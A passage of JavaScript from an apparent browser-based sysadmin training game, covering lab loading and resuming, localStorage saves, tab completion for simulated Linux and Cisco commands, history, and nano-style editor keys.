      || !!(dev.f2b&&dev.f2b.banned.includes(ip)) || (dev.iptables && dev.iptables.INPUT.some(r=>r.src===ip&&/^(DROP|REJECT)$/.test(r.target)));
}

/* --------------------------------- toast --------------------------------- */
let toastT=null;
function toast(msg){ const t=$('#toast'); t.textContent=msg; t.classList.add('show'); clearTimeout(toastT); toastT=setTimeout(()=>t.classList.remove('show'),3200); }

/* ------------------------------ mission load ----------------------------- */
/* fresh start of any mission-shaped object: a lab, a pager incident, or the sandbox */
function enterMission(m){
  if(world.editor.open) closeEditor();
  world.mission=m; world.net=null; world.events={}; world.met=new Set(); world.missionDone=false;
  world.hintLvl={}; world.hintsUsed=0; world.cmds=[]; world.earned=0; world.fin=null; world.ask=null; world.startedAt=Date.now();
  m.setup();
  out().replaceChildren(); enterStage();
}
function loadMission(i){
  leaveModes(); const m=MISSIONS[i]; world.mode="lab"; world.current=i; dropSnap(m.id);
  enterMission(m);
  const L=labText(m);
  printLine(t('lab_banner',{n:stepOf(m),title:L.title}),'info');
  printLine(t(D().kind==='cisco'?'greet_ios':'greet_linux',{host:D().hostname}),'sys');
  if(consoleIds().length>1) printLine(t('greet_multi'),'sys');
  renderAll(); check();
  $('#nextBtn').disabled = !(world.completed.has(m.id)&&i<MISSIONS.length-1);
  showPane(isNarrow()?'left':'center'); save();
}
/* Leaving a lab parks it (js/persist.js); coming back resumes exactly where the player left off. */
function openLab(i){
  if(world.mode==='lab'&&world.mission===MISSIONS[i]&&!world.missionDone){ showPane('center'); return; }
  parkLab(); if(sessions[MISSIONS[i].id]&&resumeSnap(MISSIONS[i].id)){ showPane('center'); return; }
  loadMission(i);
}

/* --------------------------------- save ---------------------------------- */
function save(){ try{ localStorage.setItem(LS_KEY, JSON.stringify({ v:2, xp:world.xp, completed:[...world.completed], awards:world.awards, exams:world.exams, log:world.log, lang:LANG, pager:world.pagerBest||null, open:world.mode==='pager'?world.lastOpen:(world.lastOpen=liveId()||world.lastOpen) })); }catch(e){} accountTouch(); }
function load(){
  try{
    const raw=localStorage.getItem(LS_KEY); if(!raw) return;
    const s=JSON.parse(raw);
    if(Array.isArray(s.completed)) world.completed=new Set(s.completed);
    if(s.awards&&typeof s.awards==='object') for(const k in s.awards){ if([XP_FULL,XP_REVEALED].includes(s.awards[k])) world.awards[k]=s.awards[k]; }
    // v1 saves only stored a running total: rebuild it from the labs actually completed
    if(!s.v) MISSIONS.filter(m=>world.completed.has(m.id)).forEach(m=>m.objectives.forEach(o=>{ world.awards[m.id+':'+o.id]=XP_FULL; }));
    world.exams=cleanExams(s.exams); world.log=cleanLog(s.log);
    if(s.lang) setLang(s.lang,true);
    if(typeof s.open==='string') world.lastOpen=s.open;
    if(s.pager&&typeof s.pager.score==='number') world.pagerBest=s.pager;
  }catch(e){}
}

/* ------------------------------- input wiring ---------------------------- */
const LINUX_CMDS=['ls','cd','pwd','cat','head','tail','grep','nano','whoami','id','hostname','uname','ps','df','free','date','uptime','echo','history','man','ip','ifconfig','ping','systemctl','service','curl','wget','ss','netstat','ufw','iptables','apt','apt-get','docker','make','mkdir','touch','rm','chmod','chown','sudo','clear','help','hint','objectives','mission','exit'];
const CISCO_CMDS=['enable','configure','interface','ip','no','show','write','copy','hostname','vlan','name','switchport','exit','end','ping','connect','disable','description','shutdown','help'];
const SUB_CMDS={ systemctl:['start','stop','restart','enable','disable','reload','status','is-active','is-enabled'], docker:['build','run','ps','images','logs','tag','push','pull','stop','start','rm','rmi','exec','version'],
  ufw:['allow','deny','enable','disable','status','insert','delete','reset'], ip:['addr','link','route'], apt:['update','install'] };
const CISCO_SUB={ configure:['terminal'], show:['running-config','startup-config','ip','vlan','interfaces','version','clock'], write:['memory'], copy:['running-config'], switchport:['mode','access','trunk'], ip:['address','route'], no:['shutdown','ip'] };
const PATH_CMDS=['ls','cd','cat','less','more','head','tail','grep','nano','vi','vim','rm','touch','mkdir'];

function autocomplete(input){
  try{
    if(world.ask) return;
    const full=input.value, cut=Math.max(full.lastIndexOf('|'),full.lastIndexOf('&'),full.lastIndexOf(';'))+1;
    const lead=full.slice(0,cut)+(/^\s*/.exec(full.slice(cut))[0]), v=full.slice(lead.length), parts=v.split(/\s+/);
    const cisco=D().kind==='cisco', ci=parts[0]==='sudo'?1:0, last=parts[parts.length-1];
    const set=(w,sp)=>{ parts[parts.length-1]=w; input.value=lead+parts.join(' ')+(sp?' ':''); };
    const offer=pool=>{
      const hit=[...new Set(pool)].filter(c=>c.startsWith(last));
      if(hit.length===1) set(hit[0],true);
      else if(hit.length>1){
        let pre=hit[0]; hit.forEach(h=>{ while(!h.startsWith(pre)) pre=pre.slice(0,-1); });
        if(pre.length>last.length) set(pre,false); else { printCmdEcho(full); printLine(hit.join('   '),'sys'); }
      }
      return hit.length;
    };
    if(parts.length-1===ci&&!last.includes('/')) return void offer(cisco?CISCO_CMDS:LINUX_CMDS);
    const cmd=parts[ci];
    if(cisco){ const key=Object.keys(CISCO_SUB).find(k=>cmd.length>1&&k.startsWith(cmd)); if(key&&parts.length===2) offer(CISCO_SUB[key]); return; }
    if(parts.length-1===ci+1&&SUB_CMDS[cmd]&&offer(SUB_CMDS[cmd])) return;
    if(!PATH_CMDS.includes(cmd)&&!last.includes('/')&&!['-f','<','>','>>'].includes(parts[parts.length-2])&&cmd!=='git') return;
    const slash=last.lastIndexOf('/'), dirPart=slash>=0?last.slice(0,slash+1):'', base=slash>=0?last.slice(slash+1):last;
    const dir=resolvePath(dirPart||'.'), kids=childrenOf(dir).filter(k=>k.startsWith(base)&&(base[0]==='.'||k[0]!=='.'));
    if(kids.length===1){ const f=(dir==='/'?'/':dir+'/')+kids[0], isDir=(fsGet(f)||{}).t==='d'; set(dirPart+kids[0]+(isDir?'/':''),!isDir); }
    else if(kids.length>1){ let pre=kids[0]; kids.forEach(h=>{ while(!h.startsWith(pre)) pre=pre.slice(0,-1); }); if(pre.length>base.length) set(dirPart+pre,false); else { printCmdEcho(full); printLine(kids.join('   '),'sys'); } }
  }catch(e){ /* completion is best-effort */ }
}
function historyStep(input,dir){
  if(!world.history.length) return;
  world.histIdx=Math.min(world.history.length,Math.max(0,world.histIdx+dir)); input.value=world.history[world.histIdx]||''; moveCaretEnd(input);
}
function cancelLine(input){ printCmdEcho(input.value+'^C'); input.value=''; if(world.ask){ const q=world.ask; world.ask=null; q.cb(null); refreshPrompt(); } }
function moveCaretEnd(i){ setTimeout(()=>{ i.selectionStart=i.selectionEnd=i.value.length; },0); }
function cutLine(area){
  const v=area.value, p=area.selectionStart;
  const s=v.lastIndexOf('\n',p-1)+1; let e=v.indexOf('\n',p); e = e===-1 ? v.length : e+1;
  area.value=v.slice(0,s)+v.slice(e); area.selectionStart=area.selectionEnd=s;
}

function wire(){
  const input=$('#cmd'); let release=false;
  term().addEventListener('click',(e)=>{ if(!/^(INPUT|BUTTON|SUMMARY|A)$/.test(e.target.tagName)&&!window.getSelection().toString()) input.focus(); });
  input.addEventListener('keydown',(e)=>{
    if(e.key==='Tab'){
      // Tab completes, but never traps: it moves focus on an empty line, on Shift+Tab, or after Esc
      if(!input.value.trim()||release||e.shiftKey){ release=false; return; }
      e.preventDefault(); autocomplete(input); return;
    }
    release=e.key==='Escape';
    if(e.key==='Enter'){ const v=input.value; input.value=''; runCommand(v); }
    else if(e.key==='ArrowUp'){ e.preventDefault(); historyStep(input,-1); }
    else if(e.key==='ArrowDown'){ e.preventDefault(); historyStep(input,1); }
    else if(e.ctrlKey&&(e.key==='l'||e.key==='L')){ e.preventDefault(); out().replaceChildren(); }
    else if(e.ctrlKey&&(e.key==='c'||e.key==='C')){ if(!window.getSelection().toString()){ e.preventDefault(); cancelLine(input); } }
  });
  const edArea=$('#ed-area');
  let swallowEnter=false;   // real nano asks for a file name after ^O; accept that Enter without inserting it
  edArea.addEventListener('keydown',(e)=>{
    const k=e.key.toLowerCase();
    if(k==='enter'&&swallowEnter){ e.preventDefault(); swallowEnter=false; return; }
    if(k!=='control') swallowEnter=false;
    if(e.ctrlKey&&(k==='o'||k==='s')){ e.preventDefault(); swallowEnter=k==='o'; editorWrite(); }
    else if(e.ctrlKey&&k==='x'){ e.preventDefault(); requestCloseEditor(); }
    else if(e.ctrlKey&&k==='k'){ e.preventDefault(); cutLine(edArea); }
  });
  $('#editor').addEventListener('keydown',(e)=>{
    if(!world.editor.asking) return;
    const k=e.key.toLowerCase();
    if(k==='y'||k==='n'){ e.preventDefault(); answerEditor(k==='y'); }
    else if(k==='escape'||(e.ctrlKey&&k==='c')){ e.preventDefault(); answerEditor(null); }
  });
  $('#edSaveBtn').onclick=()=>{ editorWrite(); edArea.focus(); };
  $('#edExitBtn').onclick=requestCloseEditor;
  $('#edYes').onclick=()=>answerEditor(true); $('#edNo').onclick=()=>answerEditor(false); $('#edCancel').onclick=()=>answerEditor(null);
  wireUI(input);
}

/* --------------------------------- boot ---------------------------------- */
function boot(){
  if(!localStorageHasLang()) setLang(/^id\b/i.test(navigator.language||'')?'id':'en',true);
  load();
  syncXP();
  wire(); applyLang();
  bootSessions(); bootAccount();
}
function localStorageHasLang(){ try{ return !!(JSON.parse(localStorage.getItem(LS_KEY)||'{}').lang); }catch(e){ return false; } }
document.addEventListener('DOMContentLoaded', boot);
